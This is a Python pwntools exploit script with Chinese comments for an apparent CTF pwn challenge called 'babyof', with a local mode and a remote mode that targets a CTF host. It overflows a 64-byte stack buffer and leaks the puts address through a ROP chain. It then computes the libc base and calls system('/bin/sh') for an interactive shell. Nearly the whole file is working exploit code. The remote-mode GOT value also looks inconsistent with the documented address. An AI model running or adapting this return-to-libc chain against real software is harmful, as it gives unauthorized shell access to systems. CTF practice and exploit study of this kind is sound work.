#!/usr/bin/env python3
"""
babyof 栈溢出漏洞利用脚本 (本地版本)

漏洞分析:
- 缓冲区大小: 0x40 (64字节)
- 读取大小: 0x100 (256字节)
- 溢出: 可覆盖 saved rbp (8字节) + return address

利用策略:
1. 第一次溢出: 泄露 libc 中 puts 的地址
2. 计算 libc base 地址
3. 第二次溢出: 调用 system("/bin/sh")

关键地址 (从二进制分析):
- ret_add: 0x400506 - ret gadget (用于栈对齐)
- pop_rdi: 0x400743 - pop rdi; ret gadget
- main_add: 0x400632 - 漏洞函数地址
- puts_got: 0x601018 - puts的GOT表地址
- puts_plt: 0x400520 - puts的PLT表地址
"""

from pwn import *

# 设置上下文
context(os='linux', arch='amd64', log_level='debug')

# 连接方式选择
import sys
if len(sys.argv) > 1 and sys.argv[1] == 'remote':
    # 远程连接 (原exp的地址)
    p = remote('node4.anna.nssctf.cn', 28374)
    # 远程使用的地址 (可能是特定libc版本)
    puts_got = 0x31550
else:
    # 本地调试
    p = process('./babyof')
    # 本地正确的GOT地址
    puts_got = 0x601018

# 二进制中的固定地址
ret_add = 0x400506      # ret gadget (用于栈对齐)
pop_rdi = 0x400743      # pop rdi; ret
main_add = 0x400632     # 漏洞函数地址
puts_plt = 0x400520     # puts@PLT

elf = ELF('./babyof')

# ==================== 第一次溢出: 泄露 libc 地址 ====================
print("\n[*] Stage 1: Leaking libc address...")

# payload结构: padding + pop_rdi + puts_got + puts_plt + main
# 执行流程: puts(puts_got) -> 返回main
payload1 = b'a' * (0x40 + 8)  # padding: buffer + saved rbp
payload1 += p64(pop_rdi)       # 设置 rdi = puts_got
payload1 += p64(puts_got)      # puts 的实际地址
payload1 += p64(puts_plt)      # 调用 puts
payload1 += p64(main_add)      # 返回 main 重新执行

p.sendlineafter(b'overflow?\n', payload1)

# 接收泄露的地址
puts_addr = u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
print(f"[+] Leaked puts address: {hex(puts_addr)}")

# 使用 LibcSearcher 或已知偏移计算 libc base
try:
    from LibcSearcher import *
    libc = LibcSearcher('puts', puts_addr)
    libc_base = puts_addr - libc.dump('puts')
    system_add = libc_base + libc.dump('system')
    bin_sh_add = libc_base + libc.dump('str_bin_sh')
except:
    # 如果 LibcSearcher 不可用，使用 Ubuntu 18.04 的偏移
    libc_base = puts_addr - 0x080aa0
    system_add = libc_base + 0x04f550
    bin_sh_add = libc_base + 0x1b3e1a

print(f"[+] Libc base: {hex(libc_base)}")
print(f"[+] system: {hex(system_add)}")
print(f"[+] /bin/sh: {hex(bin_sh_add)}")

# ==================== 第二次溢出: getshell ====================
print("\n[*] Stage 2: Getting shell...")

# payload结构: padding + ret + pop_rdi + bin_sh + system
# ret gadget 用于栈对齐 (system 需要 16字节对齐)
payload2 = b'a' * (0x40 + 8)   # padding
payload2 += p64(ret_add)       # 栈对齐
payload2 += p64(pop_rdi)       # 设置 rdi = "/bin/sh"
payload2 += p64(bin_sh_add)    # "/bin/sh" 字符串地址
payload2 += p64(system_add)    # 调用 system

p.sendlineafter(b'overflow?\n', payload2)

# 交互
p.interactive()
